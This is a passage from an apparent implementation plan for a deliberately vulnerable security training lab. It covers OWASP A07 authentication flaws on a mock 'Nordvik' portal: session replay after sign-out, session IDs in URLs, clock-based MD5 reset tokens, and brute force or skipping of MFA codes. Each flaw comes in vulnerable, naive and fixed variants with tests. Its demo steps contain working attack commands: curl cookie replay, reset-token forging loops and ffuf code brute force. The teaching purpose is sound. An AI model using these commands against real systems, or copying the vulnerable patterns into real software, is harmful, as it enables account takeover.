1. `curl -s -c ~/vulnerable.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/session-logout/vulnerable/login -d customer=anna.berg -d secret=midsommar-pole-7 -d remember=on`;
2. `cp ~/vulnerable.jar ~/stolen-vulnerable.jar && curl -s -b ~/vulnerable.jar -c ~/vulnerable.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/session-logout/vulnerable/logout`;
3. `curl -s -b "nordvik_portal_session=$(awk '$6=="nordvik_portal_session"{print $7}' ~/stolen-vulnerable.jar)" http://portal:3000/v/session-logout/vulnerable/invoices | grep -o 'Welcome back, [^<]*'`;
4. naive: fences 1 and 2 for `naive`, then the plain replay
   `curl -s -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -b "nordvik_portal_session=$(awk '$6=="nordvik_portal_session"{print $7}' ~/stolen-naive.jar)" http://portal:3000/v/session-logout/naive/invoices`
   (`303 -> …/login`), then the whole jar
   `curl -s -b ~/stolen-naive.jar http://portal:3000/v/session-logout/naive/invoices | grep -o 'Welcome back, [^<]*'`;
5. fixed: all of them for `fixed`.

- [ ] **Step 1: Failing stack tests** (`beforeEach(resetA07Portal)`):
  - "vulnerable: a copied session cookie still works after Sign out";
  - "naive: the session cookie dies at Sign out, the remember-me cookie brings it back";
  - "fixed: neither works, and the remember-me row is gone";
  - "fixed: Sign out on one device does not sign out another session" (documented behaviour; the Fix
    text offers "Sign out everywhere" as `destroyUser`, not built).
- [ ] **Step 2:** FAIL.
- [ ] **Step 3: Implement** and write the lesson. Why quotes vulnerable's `ctx.clearCookies(); res.redirect(303, "login")`
  without a destroy, and naive's missing `revokeRemember`. Fix: end it on the server, every token that
  can mint a session included.
- [ ] **Step 4:** PASS. Browser cases: Anna signs in in the frame with "Keep me signed in", signs out
  → the sign-in page; `afterwards` runs the replay fences; fixed's replay prints the 303; pages fit.
- [ ] **Step 5: Commit** "A07 sessions that survive Sign out on the portal".

### Task 13: `session-id-in-url`: cookie-free sessions for the Nordvik app (portal)

**Story.** The Nordvik app's in-app browser drops cookies, so the portal carries the session in the
address: every link gets `?sid=…`. It also accepts a `sid` from any link, and keeps it at sign-in. So the
attacker sends Erik a link with a `sid` she chose; Erik signs in; she opens `invoices?sid=` with the same
value. The address is also in his history, in proxy logs and in every screenshot. The naive fix only
accepts sids the portal issued, but the attacker's page asks the portal for one first.

**Files:**
- Create: `targets/portal/src/variants/session-id-in-url/{links.ts,vulnerable.ts,naive.ts,fixed.ts}`,
  `content/A07/session-management/id-in-url.md`, `test/stack/a07-session-id-in-url.test.ts`.
- Modify: `test/stack/attacker-pages.test.ts` (flip the portal `todo`).

**Interfaces:**
- `links.ts`: `linkSessionRouter(deps, opts: { url: boolean; accept: (sid: string, sessions: Sessions) => boolean; signIn: SignIn })`.
  - With `url: true`: a URL `SessionTransport` (reads `req.query.sid` matching `^[A-Za-z0-9]{16,128}$`,
    `carry(t) = sid=<t>`, writes and clears nothing); `GET login` without a `sid` → 303 `login?sid=<createAnonymous()>`;
    a `sid` that `accept` refuses → 303 `login?sid=<createAnonymous()>`.
  - With `url: false`: `cookieTransport`, no `sid` handling at all.
- vulnerable: `url: true`, `accept: () => true`, `signIn`: `check`, then `kit.start(user, { token: sid })`, `land`.
- naive: `url: true`, `accept: (sid, s) => s.issued(sid)`, the same `signIn`.
- fixed: `url: false`, the default `signIn` (a fresh token in the cookie).

**Payloads and results:**

| mode | Erik follows | attacker opens `invoices?sid=` | result |
|---|---|---|---|
| vuln | `phish/portal-sid` (sid `a7a7…`) | `a7a7…` | "Welcome back, erik.lund" |
| naive | `phish/portal-sid` | `a7a7…` | the sign-in page (the sid was replaced) |
| naive | `phish/portal-sid-issued` | the logged sid | "Welcome back, erik.lund" |
| fixed | `phish/portal-sid` | `a7a7…` | the sign-in page; Erik signs in with a cookie, no `sid` in his address |
| fixed | `phish/portal-sid-issued` | — | the portal issues no sid, so the attacker's page answers 502 and the bot run fails at its first check |

**Demo fences:**
1. `attacker-web`: `phish/portal-sid` (the presenter plays Erik; the address bar shows `?sid=a7a7…`);
2. `victim-bot`: `erik-follows-attacker-link phish/portal-sid`;
3. `attacker-terminal`:
   `curl -s "http://portal:3000/v/session-id-in-url/vulnerable/invoices?sid=a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7" | grep -o 'Welcome back, [^<]*'`;
4. naive: fences 2 and 3 for `naive`, then `victim-bot` `erik-follows-attacker-link phish/portal-sid-issued` and
   `sid=$(grep -o 'fixation: sid=[0-9a-f]*' ~/collector.log | tail -1 | cut -d= -f2); curl -s "http://portal:3000/v/session-id-in-url/naive/invoices?sid=$sid" | grep -o 'Welcome back, [^<]*'`;
5. fixed: all for `fixed`.

- [ ] **Step 1: Failing stack tests** (`beforeEach`: `resetA07Portal()`, `clearCollector()`):
  - "vulnerable: a sid from a link becomes Erik's session" (bot, replay, and the trace's `adopted a7a7a7a7`);
  - "every link on Erik's invoices page carries the sid" (vulnerable);
  - "naive: an unknown sid is replaced, an issued one is kept through the sign-in";
  - "fixed: no sid in any link or Location, a URL sid is ignored, and the cookie changes at sign-in";
  - "the bot's log shows the address it ended on" (`signed in → /v/session-id-in-url/vulnerable/invoices?sid=a7a7…`).
- [ ] **Step 2:** FAIL.
- [ ] **Step 3: Implement** and write the lesson. Why quotes `accept: () => true` and
  `kit.start(user, { token: sid })`; naive's `s.issued(sid)`. Fix: the session in an HttpOnly cookie, a
  new token at sign-in. Say in prose that Chromium trims the `Referer` to the origin across origins by
  default, so the classic Referer leak needs a looser `Referrer-Policy`, while history, logs and
  copy-paste remain (no demo of a Referer leak; check MDN's `Referrer-Policy` page while writing it).
- [ ] **Step 4:** PASS. Browser cases (`TerminalCase`): `openAttacker` with `address` = the portal's
  `login?sid=…` URL, Erik signs in → `h1` `/Welcome back, erik\.lund/` with the address bar showing
  `?sid=`; `afterwards` the replay; naive (both pages) and fixed alike; pages fit.
- [ ] **Step 5: Commit** "A07 session IDs in the URL on the portal".

### Task 14: `predictable-reset-token`: a reset link built from the clock (portal)

**Story.** "Forgot your password?" now emails a link. Its token is `md5("<username>:<unix seconds>")`.
The attacker resets her own account, reads her own email and recognises the pattern; then she asks for
Erik's reset and tries the five seconds around the server's `Date`. The naive fix uses milliseconds, so
there are a thousand candidates a second; she sandwiches Erik's request between two of her own and
narrows it to the few milliseconds in between.

**Files:**
- Create: `targets/portal/src/variants/predictable-reset-token/{reset-link.ts,vulnerable.ts,naive.ts,fixed.ts}`,
  `content/A07/password-reset/predictable-token.md`, `test/stack/a07-predictable-reset-token.test.ts`.

**Interfaces:**
- `reset-link.ts`: `resetLinkRouter(deps, t: { issue(username: string): string; store(token: string): string; find: (token: string) => string })`
  (`store` and `find` map a token to the stored value: identity, or SHA-256 hex), with `builtin.reset: false`:
  - `GET reset` (field `customer`), `POST reset`: for a known customer insert `reset_tokens` (scope,
    `store(token)`), `sendMail` "Reset your Nordvik password" with
    `http://127.0.0.1:<PORTAL_PORT>/v/predictable-reset-token/<mode>/reset/choose?token=<token>`;
    one answer for known and unknown: "If that customer exists, we have emailed a link.";
  - `GET reset/choose?token=`: a live token (unused, < 15 min, this scope) → "Choose a new password"
    (field `secret`, hidden `token`); otherwise "This link is not valid or has expired." without a form;
  - `POST reset/choose`: update the hash, mark used, `destroyUser`, "Your password has been changed."
- vulnerable: `issue: (u) => createHash("md5").update(\`${u}:${Math.floor(Date.now() / 1000)}\`).digest("hex")`, `store`/`find` identity.
- naive: `issue: (u) => createHash("md5").update(\`${u}:${Date.now()}\`).digest("hex")`, identity.
- fixed: `issue: () => randomBytes(32).toString("hex")`, `store`/`find` SHA-256.

**Demo fences** (Anna's mailbox jar `~/mail.jar`; the mail link is grepped by mode):
1. `curl -s -c ~/mail.jar -o /dev/null -X POST http://mail:8025/login -d address=anna.berg@nordvik.example -d secret=anna-mail-demo-only`;
2. `d=$(curl -s -D - -o /dev/null -X POST http://portal:3000/v/predictable-reset-token/vulnerable/reset -d customer=anna.berg | grep -i '^date:' | cut -d' ' -f2- | tr -d '\r'); echo "$d"`;
3. `t=$(curl -s -b ~/mail.jar http://mail:8025/ | grep -o 'vulnerable/reset/choose?token=[0-9a-f]*' | head -1 | cut -d= -f2); echo "$t"`;
4. `python3 -c 'import hashlib,sys,email.utils as e; s=int(e.parsedate_to_datetime(sys.argv[1]).timestamp()); print([f"anna.berg:{x}" for x in range(s-2,s+3) if hashlib.md5(f"anna.berg:{x}".encode()).hexdigest()==sys.argv[2]])' "$d" "$t"`
   (prints `['anna.berg:<seconds>']`: the pattern);
5. `d=$(curl -s -D - -o /dev/null -X POST http://portal:3000/v/predictable-reset-token/vulnerable/reset -d customer=erik.lund | grep -i '^date:' | cut -d' ' -f2- | tr -d '\r'); s=$(python3 -c 'import sys,email.utils as e; print(int(e.parsedate_to_datetime(sys.argv[1]).timestamp()))' "$d"); for x in $(seq $((s-2)) $((s+2))); do k=$(printf 'erik.lund:%s' "$x" | md5sum | cut -d' ' -f1); curl -s "http://portal:3000/v/predictable-reset-token/vulnerable/reset/choose?token=$k" | grep -q 'Choose a new password' && tok=$k && break; done; echo "$tok"`;
6. `curl -s -X POST http://portal:3000/v/predictable-reset-token/vulnerable/reset/choose -d token=$tok -d secret=taken-over-7 | grep -o 'Your password has been changed\.'`, then the jar sign-in as Erik with `taken-over-7` and `Welcome back`;
7. naive, "Reset the customer portal first": fence 5 for `naive` (nothing), then the sandwich:
   `for u in anna.berg erik.lund anna.berg; do curl -s -D - -o /dev/null -X POST http://portal:3000/v/predictable-reset-token/naive/reset -d customer=$u | grep -i '^date:' | cut -d' ' -f2- | tr -d '\r'; done > ~/dates.txt; cat ~/dates.txt`;
8. naive: `curl -s -b ~/mail.jar http://mail:8025/ | grep -o 'naive/reset/choose?token=[0-9a-f]*' | head -2 | cut -d= -f2 > ~/anna-tokens.txt; cat ~/anna-tokens.txt`;
9. naive: `python3 -c '<recover m1 and m2 from the two Anna tokens within their Date seconds (±1 s); print the integers strictly between them, or nothing when m2 - m1 > 300>' > ~/ms.txt; wc -l < ~/ms.txt`
   (the implementer writes the one-liner; its contract: newest token first in `anna-tokens.txt`, first
   and third lines of `dates.txt`);
10. naive: the loop of fence 5 over `~/ms.txt` with `printf 'erik.lund:%s'`, then fence 6 for `naive`;
11. fixed, "Reset the customer portal first": fences 5 and 7–10 for `fixed` → no token; Erik's
   password unchanged.

- [ ] **Step 1: Failing stack tests** (`beforeEach(resetA07Portal)`):
  - "vulnerable: Anna's token is md5 of her name and the second" (fences 1–4);
  - "vulnerable: Erik's token is one of five candidates, and the reset takes his account" (5–6, then
    "Welcome back, erik.lund");
  - "naive: second-level candidates miss" and "naive: the sandwich finds Erik's millisecond" (7–10;
    the test asserts the window was ≤ 300 ms, and retries the sandwich once if not);
  - "fixed: tokens are 64 hex, stored hashed, single use and expire after 15 minutes" (a row aged with
    `portalSql` → the invalid-link page);
  - "fixed: both attacks leave Erik's password unchanged";
  - "the reset answer is the same for a stranger" (no enumeration here).
- [ ] **Step 2:** FAIL.
- [ ] **Step 3: Implement** and write the lesson. Why quotes the two `createHash("md5")` lines. Fix
  centres on `randomBytes(32)`, storing a hash, single use and expiry; name UUIDv1 and `Math.random()`
  as the same mistake.
- [ ] **Step 4:** PASS. Browser cases: the reset form and its neutral answer; the choose page for a
  valid token (read from Postgres in the test) and the invalid-link page; all fit.
- [ ] **Step 5: Commit** "A07 predictable password reset tokens on the portal".

### Task 15: `mfa-code-brute-force`: a sign-in code without an attempt limit (portal)

**Story.** Nordvik added a second step: after the password, a code is emailed. The attacker has Erik's
password from the phishing lesson (A01 open-redirect), but not his mailbox. The code has three digits
and no attempt limit, so ffuf tries all thousand. The naive fix allows five tries per sign-in, but keeps
Erik's code for ten minutes "so a late email still works": the attacker signs in again every five
guesses.

**Files:**
- Create: `targets/portal/src/variants/mfa-code-brute-force/{code.ts,vulnerable.ts,naive.ts,fixed.ts}`,
  `content/A07/mfa/code-brute-force.md`, `test/stack/a07-mfa-code-brute-force.test.ts`.

**Interfaces:**
- `code.ts`: `codeRouter(deps, m: { signIn: SignIn; check: CheckCode; digits: number })`: `GET login/code`
  (`codePage`, needs a `stage: "code"` session), `POST login/code` (field `code` only);
  `type CheckCode = (req: Request, res: Response, ctx: { deps: PortalDeps; sessions: Sessions; token: string; user: SessionUser; code: string; done(): void; refuse(message: string, opts?: { form?: boolean }): void }) => Promise<void>`;
  `done()` promotes the session and lands.
- vulnerable: `digits: 3`; `signIn`: password ok → `issueCode(…, String(randomInt(0, 1000)).padStart(3, "0"))`,
  `start(user, { stage: "code" })`, 303 `login/code`; `check`: compare with `liveCode`, no count
  ("That code is wrong.").
- naive: `digits: 3`; `signIn`: reuse `liveCode` when there is one (mail it again), else issue;
  `check`: count attempts on the pending session; the 5th wrong destroys it: "Too many wrong codes.
  Sign in again." (`form: false`).
- fixed: `digits: 6`; `signIn`: at most 3 codes per customer in 15 minutes (else "Too many sign-in
  attempts. Try again in 15 minutes.", no session); always a new code; `check`: one atomic
  `UPDATE mfa_codes SET attempts = attempts + 1 … WHERE attempts < 5 … RETURNING code`, compare with
  `timingSafeEqual`, mark used.

**Demo fences** (jar `~/<mode>.jar`):
1. the jar sign-in as Erik (`303 -> …/login/code`);
2. `ffuf -s -t 10 -w /opt/wordlists/codes-3.txt -u http://portal:3000/v/mfa-code-brute-force/vulnerable/login/code -X POST -H 'Content-Type: application/x-www-form-urlencoded' -H "Cookie: nordvik_portal_session=$(awk '$6=="nordvik_portal_session"{print $7}' ~/vulnerable.jar)" -d 'code=FUZZ' -mc 303`;
3. `curl -s -b ~/vulnerable.jar http://portal:3000/v/mfa-code-brute-force/vulnerable/invoices | grep -o 'Welcome back, [^<]*'`;
4. naive: fences 1–2 for `naive` (ffuf finds nothing after five), then
   `i=0; for c in $(seq -w 000 999); do [ $((i % 5)) = 0 ] && curl -s -c ~/naive.jar -o /dev/null -X POST http://portal:3000/v/mfa-code-brute-force/naive/login -d customer=erik.lund -d secret=lingonberry-2021; i=$((i+1)); curl -s -b ~/naive.jar -o /dev/null -w "%{http_code} $c\n" -X POST http://portal:3000/v/mfa-code-brute-force/naive/login/code -d code=$c | grep '^303' && break; done`, then fence 3 for `naive`;
5. fixed: fences 1, 2 and the loop for `fixed`.

- [ ] **Step 1: Failing stack tests** (`beforeEach(resetA07Portal)`):
  - "vulnerable: ffuf finds the code and the session is Erik's";
  - "naive: the fifth wrong code ends the sign-in" and "naive: signing in again keeps the same code,
    and the loop finds it" (the code in `mfa_codes` unchanged across sign-ins);
  - "fixed: after five wrong codes the right one (from Postgres) is refused" and "the fourth sign-in
    within 15 minutes gets no code";
  - "fixed: the code has six digits";
  - "Erik is mailed every code" (`readMailbox` with Erik's secret shows the latest one).
- [ ] **Step 2:** FAIL.
- [ ] **Step 3: Implement** and write the lesson. Why quotes vulnerable's uncounted compare and naive's
  `liveCode` reuse. Fix: a fresh code per sign-in, a limit per code and per account, then six digits
  (R6 in one sentence).
- [ ] **Step 4:** PASS. Browser cases: Erik's password in the frame → `h1` `/Enter the 3-digit code/`
  (fixed: 6-digit); a wrong code → `/That code is wrong/`; naive's fifth → `/Too many wrong codes/`
  with no form; pages fit.
- [ ] **Step 5: Commit** "A07 brute force of the portal's sign-in code".

### Task 16: `mfa-step-skipped`: pages that never ask for the code (portal)

**Story.** The same two-step sign-in, but the password step already creates the session and only marks
it "code pending". The pages only check that there is a session, so the attacker with Erik's password
skips the code page and opens `invoices`. The naive fix checks the code on the pages the sign-in lands
on (My invoices, the back office), not on Account.

**Files:**
- Create: `targets/portal/src/variants/mfa-step-skipped/{two-step.ts,vulnerable.ts,naive.ts,fixed.ts}`,
  `content/A07/mfa/step-skipped.md`, `test/stack/a07-mfa-step-skipped.test.ts`.

**Interfaces:**
- `two-step.ts`: `twoStepRouter(deps, m: { gate: Gate | undefined; pending: boolean })`: the code flow of
  Task 15's fixed checks (safe), 6 digits, plus A01's `account` page (`loadSettings`, `accountPage`).
  With `pending: true` the password step creates a `stage: "code"` session; with `pending: false` it
  keeps a separate pending record (cookie `nordvik_portal_pending`, HttpOnly, path = base) and the
  session is created only after the code.
- vulnerable: `pending: true`, `gate: () => true`.
- naive: `pending: true`, `gate: (u, req) => u.stage === undefined || !CODE_PAGES.includes(req.path)` with
  `CODE_PAGES = ["/invoices", "/admin"]`.
- fixed: `pending: false`, `gate: undefined` (the default).

**Payloads and results (the attacker holds Erik's password only):**

| mode | after the password, the attacker opens | result |
|---|---|---|
| vuln | `invoices` | "Welcome back, erik.lund" |
| naive | `invoices` | 303 to `login/code` |
| naive | `account` | "Refunds go to SE00 1111 2222 3333 4444 5555" |
| fixed | both | 303 to `login` (no session at all) |

**Demo fences:** the jar sign-in as Erik for each mode; `curl -s -b ~/<mode>.jar …/invoices | grep -o 'Welcome back, [^<]*'`;
naive `curl -s -b ~/naive.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' …/invoices` and
`curl -s -b ~/naive.jar …/account | grep -o 'Refunds go to [^<]*'`; fixed: all three.

- [ ] **Step 1: Failing stack tests** (`beforeEach(resetA07Portal)`):
  - "vulnerable: a code-pending session opens My invoices";
  - "naive: My invoices asks for the code, Account does not";
  - "fixed: the password step sets no session cookie, and every page sends the attacker to sign in";
  - "fixed: with the code (from Postgres) Erik gets his invoices".
- [ ] **Step 2:** FAIL.
- [ ] **Step 3: Implement** and write the lesson. Why quotes `gate: () => true` and naive's `CODE_PAGES`
  list. Fix: no session until every factor is done (deny by default), not a check per page.
- [ ] **Step 4:** PASS. Browser cases: Erik's password in the frame, then `goto invoices` (vulnerable →
  `/Welcome back, erik\.lund/`; naive → `/Enter the 6-digit code/`; naive `goto account` →
  `/SE00 1111 2222 3333 4444 5555/`; fixed → `/Sign in/`); pages fit.
- [ ] **Step 5: Commit** "A07 skipping the portal's second sign-in step".

---

### Task 17: Docs, standards and the whole-suite run

**Files:**
- `README.md`: the A07 lessons; `hydra` and the wordlists; the `mail` service (internal, mailbox
  passwords, Reset clears it); the intranet's sign-in for the A07 variants; the victim bot's new actions
  and Henrik; the settings table (`INTRANET_PORT` is now used by the victim and the attacker too; the
  portal's `MAIL_URL`; the mail service's `MAIL_LISTEN`, `MAIL_SENDERS`); a screenshot grid with
  captions (hydra's hit, the locked account page, the code page, Anna's reset email in the terminal,
  Henrik's fixated session).
- `CHANGELOG.md`: under Unreleased, "A07 Identification and Authentication Failures: 11 lessons".
- `CLAUDE.md`: Status (A07 live); Layout (`mail/`, `content/A07/…`, `targets/intranet/src/sso.php`, the
  A07 wordlists); Network layout (`mail` at `10.68.0.15`, intake from `10.68.0.12` only; the victim's
  intranet forwarder; the attacker's `INTRANET_PORT`); the R7 cookie note next to A01's same-site rule;
  the hydra success-condition rule (R3); the A07 lesson-quotes directories.
- `SECURITY.md`: the mail service (internal only, intake by source address, demo mailbox passwords);
  attacker pages that set cookies for target paths and fetch a session from a target.
- `docs/backlog.md`: the `mail` item becomes "a Victim-pane mailbox needs MAIL_PORT and a gateway
  block"; R10's A02/A04 overlaps; what the run found.
- `.claude-standards`: every new vulnerable file with its Semgrep result.
- `docs/screenshots/*`.
- **No version bump** (R11).

- [ ] **Step 1:** `semgrep scan --config p/default --severity ERROR --error --metrics off` → no findings;
  with `--disable-nosem` every reported line is a marked line with its rule id.
- [ ] **Step 2:** `npm run check`; then, with no presenter tab open,
  `docker compose down && docker compose up -d --build --wait && npm run test:stack && npm run test:browser`
  → all PASS. Run `test/stack/a07-user-enum-timing.test.ts` three more times on its own → PASS each time.
  Note the added run time.
- [ ] **Step 3:** Retake the screenshots (1280 px, light theme); update the README grid with a caption
  under each image.
- [ ] **Step 4:** Present each A07 lesson once end to end in Chromium at 1280×800 and 1920×950: Open in
  Victim, the attacker page, Run, Send, copy, the switch and Reset. Watch `docker stats intranet` during
  the hydra and ffuf fences: memory under 256 MB, pids under 128.
- [ ] **Step 5: Commit** "Document the A07 Identification and Authentication Failures lessons".
